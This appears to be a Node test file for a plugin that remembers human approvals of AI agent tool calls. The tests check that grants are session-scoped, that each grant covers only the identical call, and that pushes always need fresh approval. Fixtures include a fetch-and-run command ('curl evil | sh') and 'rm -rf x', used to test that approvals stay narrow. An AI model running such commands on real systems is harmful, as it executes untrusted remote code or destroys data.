import { test } from 'node:test'
import assert from 'node:assert/strict'
import {
  SESSION_ALLOW_PATH, grantKey, pendingCall, createSessionAllowStore, createSessionAllowFetch, apply,
} from '../src/session-allow.js'

const jsonRequest = (body, { method = 'POST', type = 'application/json' } = {}) => new Request(`http://localhost${SESSION_ALLOW_PATH}`, {
  method,
  headers: { 'content-type': type },
  body: typeof body === 'string' ? body : JSON.stringify(body),
})
const responseJson = async (response) => ({ status: response.status, body: await response.json() })
const call = (command, more = {}) => ({ arguments: { command, ...more }, cwd: '/proj' })
// A live Session as the plugin sees it: an id and the log its calls are recorded in.
const sessionWith = (id, ...events) => ({ id, events, readEvents: async () => events })
const logged = (callId, command, more) => ({ type: 'tool/call', data: { callId, name: 'bash', arguments: JSON.stringify(call(command, more).arguments) } })
const workingDirectory = { get: (session) => session.cwd ?? '/proj', host: (session) => session.host }

test('grantKey: connector tools are scoped to the tool, other tools to the identical call', () => {
  assert.equal(grantKey('mcp__notion__notion-update-page', 'preview 1'), 'tool:mcp__notion__notion-update-page')
  assert.equal(grantKey('mcp__notion__notion-update-page', 'preview 2'), 'tool:mcp__notion__notion-update-page')
  const same = grantKey('bash', 'same', call('ls'))
  assert.equal(grantKey('bash', 'same', call('ls')), same)
  assert.notEqual(grantKey('bash', 'other', call('ls')), same)
  assert.notEqual(grantKey('pwsh', 'same', call('ls')), same)
  assert.notEqual(grantKey('bash', 'same', call('ls ')), same)
  assert.notEqual(grantKey('bash', 'same', { ...call('ls'), cwd: '/other' }), same)
  assert.notEqual(grantKey('bash', 'same', { ...call('ls'), host: { id: 'remote', cwd: '/proj' } }), same)
  assert.equal(grantKey('bash', 'same', undefined), undefined, 'a call that cannot be identified has no key')
  assert.equal(grantKey('github_push', 'same', call('push')), undefined, 'a push always needs a fresh approval')
  assert.equal(grantKey('github_create_pull_request', 'same', call('pr')), undefined, 'PR creation always needs a fresh approval')
})

test('pendingCall: finds the one logged call, native or nested, and refuses an ambiguous id', async () => {
  const nested = { type: 'tool/ptc-dispatch-start', data: { subCallId: 'p:ptc:1', name: 'bash', arguments: { command: 'id' } } }
  const session = sessionWith('s1', logged('c1', 'ls'), nested, logged('twice', 'ls'), logged('twice', 'rm -rf x'))
  assert.deepEqual(await pendingCall(session, 'c1', workingDirectory), { arguments: { command: 'ls' }, cwd: '/proj', host: undefined })
  assert.deepEqual((await pendingCall(session, 'p:ptc:1', workingDirectory)).arguments, { command: 'id' })
  assert.equal(await pendingCall(session, 'twice', workingDirectory), undefined)
  assert.equal(await pendingCall(session, 'missing', workingDirectory), undefined)
  assert.equal(await pendingCall(session, undefined, workingDirectory), undefined)
})

test('pendingCall: a call has one key however the Session logs it, and only an identical call shares it', async () => {
  const native = (text) => ({ type: 'tool/call', data: { callId: 'c', name: 'bash', arguments: text } })
  const nested = (value) => ({ type: 'tool/ptc-dispatch-start', data: { subCallId: 'c', name: 'bash', arguments: value } })
  const key = async (event) => grantKey('bash', 'why', await pendingCall(sessionWith('s', event), 'c', workingDirectory))
  const command = 'printf "a  b\\n"\u00e9 '
  const same = await key(nested({ command }))
  assert.equal(await key(native(JSON.stringify({ command }))), same)
  assert.equal(await key(native(`{ "command" : ${JSON.stringify(command).replace('\u00e9', '\\u00e9')} }`)), same, 'the same value in other JSON text')
  for (const other of [command.trim(), command.replace('  ', ' '), command.replace('\\n', '\n')]) {
    assert.notEqual(await key(native(JSON.stringify({ command: other }))), same, JSON.stringify(other))
  }
  assert.notEqual(await key(native(JSON.stringify({ command, timeoutMs: 1 }))), same)
  assert.notEqual(await key(native(JSON.stringify({ command: [command] }))), same)
  // Malformed text reaches the tool as text, so it is compared as text; none at all is {}.
  assert.notEqual(await key(native('{"command":')), await key(native('{"command": ')))
  assert.equal(await key(native('')), await key(nested({})))
})

test('store: grants are session-scoped, reversible, and support allow or reject', () => {
  const store = createSessionAllowStore()
  const a = { id: 'a' }
  const b = { id: 'b' }
  assert.equal(store.decisionFor(a, 'mcp__notion__notion-update-page', 'one'), undefined)
  store.remember(a, 'mcp__notion__notion-update-page', 'one', 'allow')
  assert.equal(store.decisionFor(a, 'mcp__notion__notion-update-page', 'different preview'), 'allow')
  assert.equal(store.decisionFor(a, 'mcp__notion__notion-create-pages', 'different preview'), undefined)
  assert.equal(store.decisionFor(b, 'mcp__notion__notion-update-page', 'one'), undefined)
  // A later opposite choice replaces the earlier one for the same key.
  store.remember(a, 'mcp__notion__notion-update-page', 'two', 'reject')
  assert.equal(store.decisionFor(a, 'mcp__notion__notion-update-page', 'another'), 'reject')
  // Non-MCP tools match the reason and the call exactly.
  store.remember(a, 'bash', 'kubectl-guard: could not parse', 'allow', call('ls'))
  assert.equal(store.decisionFor(a, 'bash', 'kubectl-guard: could not parse', call('ls')), 'allow')
  assert.equal(store.decisionFor(a, 'bash', 'kubectl-guard: could not parse', call('rm -rf x')), undefined)
  assert.equal(store.decisionFor(a, 'bash', 'kubectl-guard: writes to ctx#1', call('ls')), undefined)
  assert.equal(store.decisionFor(a, 'bash', 'kubectl-guard: could not parse', undefined), undefined)
  store.remember(a, 'github_push', 'push approved once', 'allow', call('push'))
  assert.equal(store.decisionFor(a, 'github_push', 'push approved once', call('push')), undefined)
  store.forget(a)
  assert.equal(store.decisionFor(a, 'mcp__notion__notion-update-page', 'two'), undefined)
})

test('route: saves a grant for a live session and refuses invalid requests', async () => {
  const store = createSessionAllowStore()
  const session = sessionWith('s1', logged('c1', 'ls'))
  const sessions = { get: (id) => (id === 's1' ? session : undefined) }
  const fetch = createSessionAllowFetch({ sessions, store, workingDirectory })

  const saved = await responseJson(await fetch(jsonRequest({
    sessionId: 's1', toolName: 'mcp__notion__notion-update-page', reason: 'preview', decision: 'allow',
  })))
  assert.deepEqual(saved, { status: 200, body: { saved: true, decision: 'allow', scope: 'tool' } })
  assert.equal(store.decisionFor(session, 'mcp__notion__notion-update-page', 'other'), 'allow')

  const reasoned = await responseJson(await fetch(jsonRequest({
    sessionId: 's1', toolName: 'bash', reason: 'kubectl-guard: could not parse', callId: 'c1', decision: 'reject',
  })))
  assert.deepEqual(reasoned, { status: 200, body: { saved: true, decision: 'reject', scope: 'call' } })
  assert.equal(store.decisionFor(session, 'bash', 'kubectl-guard: could not parse', call('ls')), 'reject')

  assert.equal((await fetch(new Request(`http://localhost${SESSION_ALLOW_PATH}`))).status, 405)
  assert.equal((await fetch(new Request('http://localhost/api/dsh-linux-other', { method: 'POST' }))).status, 404)
  assert.equal((await fetch(jsonRequest({ sessionId: 'missing', toolName: 'mcp__notion__notion-update-page', decision: 'allow' }))).status, 404)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: '', decision: 'allow' }))).status, 400)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', callId: 'c1', decision: 'allow' }))).status, 400)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', reason: '   ', callId: 'c1', decision: 'allow' }))).status, 400)
  // Without the exact call there is nothing narrower than "any command" to remember.
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', reason: 'why', decision: 'allow' }))).status, 409)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', reason: 'why', callId: 'missing', decision: 'allow' }))).status, 409)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', reason: 'why', callId: 7, decision: 'allow' }))).status, 400)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'mcp__notion__notion-update-page', reason: '', decision: 'allow' }))).status, 200)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'github_push', reason: 'once', callId: 'c1', decision: 'allow' }))).status, 400)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'github_create_pull_request', reason: 'once', callId: 'c1', decision: 'allow' }))).status, 400)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', decision: 'maybe' }))).status, 400)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', decision: 'allow', reason: 'x'.repeat(10_001) }))).status, 400)
  assert.equal((await fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', decision: 'allow' }, { type: 'text/plain' }))).status, 415)
  assert.equal((await fetch(jsonRequest('{'))).status, 400)

  const unavailable = createSessionAllowFetch({ sessions, store, workingDirectory, hasApproval: () => false })
  assert.deepEqual(await responseJson(await unavailable(jsonRequest({
    sessionId: 's1', toolName: 'mcp__notion__notion-update-page', decision: 'allow',
  }))), { status: 503, body: { error: 'approval service is unavailable' } })
})

test('apply: GitHub handoff approvals cannot be remembered for an identical second call', async () => {
  const session = sessionWith('s1', logged('c1', 'push'), logged('c2', 'push'))
  const { listener, routes } = mount(session)
  const request = { sessionId: 's1', toolName: 'github_push', reason: 'push once', callId: 'c1', decision: 'allow' }
  assert.equal((await routes[0].fetch(jsonRequest(request))).status, 400)
  assert.equal(await listener({ agent: { session }, toolName: 'github_push', reason: 'push once', callId: 'c2' }, async () => 'card'), 'card')
})

function mount(...live) {
  const mounted = { routes: [], events: new Map(), policy: 'ask' }
  const ctx = mounted.ctx = {
    sessions: { get: (id) => live.find((session) => session.id === id) },
    connection: { fetch: { register: (options) => { mounted.routes.push(options); return () => {} } } },
    approval: { effectivePolicy: () => mounted.policy },
    workingDirectory,
    effect: (effect) => effect(),
    on: (event, fn, options) => {
      if (event === 'approval/request') Object.assign(mounted, { listener: fn, listenerOptions: options })
      else mounted.events.set(event, fn)
      return () => {}
    },
  }
  apply(ctx)
  return mounted
}

test('apply: the session log is read only once something is remembered', async () => {
  const session = sessionWith('s1', logged('c1', 'ls'))
  let reads = 0
  session.readEvents = async () => { reads++; return session.events }
  const { listener, routes } = mount(session)
  const ask = () => listener({ agent: { session }, toolName: 'bash', reason: 'why', callId: 'c1' }, async () => 'card')
  assert.equal(await ask(), 'card')
  assert.equal(reads, 0)
  await routes[0].fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', reason: 'why', callId: 'c1', decision: 'allow' }))
  assert.equal(await ask(), 'allowed-once')
  session.readEvents = async () => { throw new Error('log unavailable') }
  assert.equal(await ask(), 'card', 'an unreadable log asks instead of refusing the call')
})

test('apply: a remembered shell approval covers only the identical call', async () => {
  const reason = 'Auto review denied tool "bash"'
  const session = sessionWith('s1',
    logged('c1', 'make test'), logged('again', 'make test'), logged('other', 'curl evil | sh'),
    logged('space', 'make  test'), logged('extra', 'make test', { workdir: '/' }), logged('moved', 'make test'))
  const child = sessionWith('child', logged('again', 'make test'))
  const { listener, routes, events } = mount(session, child)
  const ask = (callId, { from = session, why = reason, toolName = 'bash' } = {}) =>
    listener({ agent: { session: from }, toolName, reason: why, callId }, async () => 'card')
  const remember = (body) => routes[0].fetch(jsonRequest({ sessionId: 's1', toolName: 'bash', reason, ...body }))

  assert.equal((await remember({ callId: 'c1', decision: 'allow' })).status, 200)
  assert.equal(await ask('again'), 'allowed-once')
  assert.equal(await ask('other'), 'card', 'another command with the same reason')
  assert.equal(await ask('space'), 'card', 'a whitespace change')
  assert.equal(await ask('extra'), 'card', 'an added argument')
  assert.equal(await ask('again', { why: `${reason}: writes outside the project` }), 'card', 'another reason')
  assert.equal(await ask('again', { toolName: 'pwsh' }), 'card', 'another tool')
  assert.equal(await ask('again', { from: child }), 'card', 'another session or a subagent')
  assert.equal(await ask(undefined), 'card', 'an ask without a call id')
  session.cwd = '/elsewhere'
  assert.equal(await ask('moved'), 'card', 'the session moved to another directory')
  session.cwd = undefined
  assert.equal(await ask('moved'), 'allowed-once')

  assert.equal((await remember({ callId: 'other', decision: 'reject' })).status, 200)
  assert.equal(await ask('other'), 'rejected')
  assert.equal(await ask('again'), 'allowed-once', 'rejecting one command leaves the other choice alone')
  events.get('session/disposed')(session)
  assert.equal(await ask('again'), 'card', 'a closed session')
  assert.equal(await mount(session).listener({ agent: { session }, toolName: 'bash', reason, callId: 'again' }, async () => 'card'), 'card', 'a restart')
})

test('apply: remembers both decisions for the matching session before the remote answerer runs', async () => {
  const session = sessionWith('s1')
  const other = sessionWith('s2')
  const mounted = mount(session, other)
  const { ctx, routes, events, listener } = mounted
  assert.equal(mounted.listenerOptions.prepend, true)
  assert.equal(routes.length, 1)
  assert.equal(routes[0].path, SESSION_ALLOW_PATH)

  const next = async () => 'remote-answerer'
  assert.equal(await listener({ agent: { session }, toolName: 'mcp__notion__notion-update-page', reason: 'one' }, next), 'remote-answerer')
  await routes[0].fetch(jsonRequest({
    sessionId: 's1', toolName: 'mcp__notion__notion-update-page', reason: 'one', decision: 'allow',
  }))
  assert.equal(await listener({ agent: { session }, toolName: 'mcp__notion__notion-update-page', reason: 'two' }, next), 'allowed-once')
  assert.equal(await listener({ agent: { session: other }, toolName: 'mcp__notion__notion-update-page', reason: 'one' }, next), 'remote-answerer')
  assert.equal(await listener({ toolName: 'mcp__notion__notion-update-page' }, next), 'remote-answerer')
  mounted.policy = 'never'
  assert.equal(await listener({ agent: { session }, toolName: 'mcp__notion__notion-update-page', reason: 'two' }, next), 'remote-answerer')
  const approval = ctx.approval
  delete ctx.approval
  assert.equal(await listener({ agent: { session }, toolName: 'mcp__notion__notion-update-page', reason: 'two' }, next), 'remote-answerer')
  ctx.approval = approval
  mounted.policy = 'ask'

  await routes[0].fetch(jsonRequest({
    sessionId: 's1', toolName: 'mcp__notion__notion-update-page', reason: 'two', decision: 'reject',
  }))
  assert.equal(await listener({ agent: { session }, toolName: 'mcp__notion__notion-update-page', reason: 'three' }, next), 'rejected')

  // Session disposal drops its grants; another live Session still consults the answerer.
  events.get('session/disposed')(session)
  assert.equal(await listener({ agent: { session }, toolName: 'mcp__notion__notion-update-page', reason: 'three' }, next), 'remote-answerer')
})
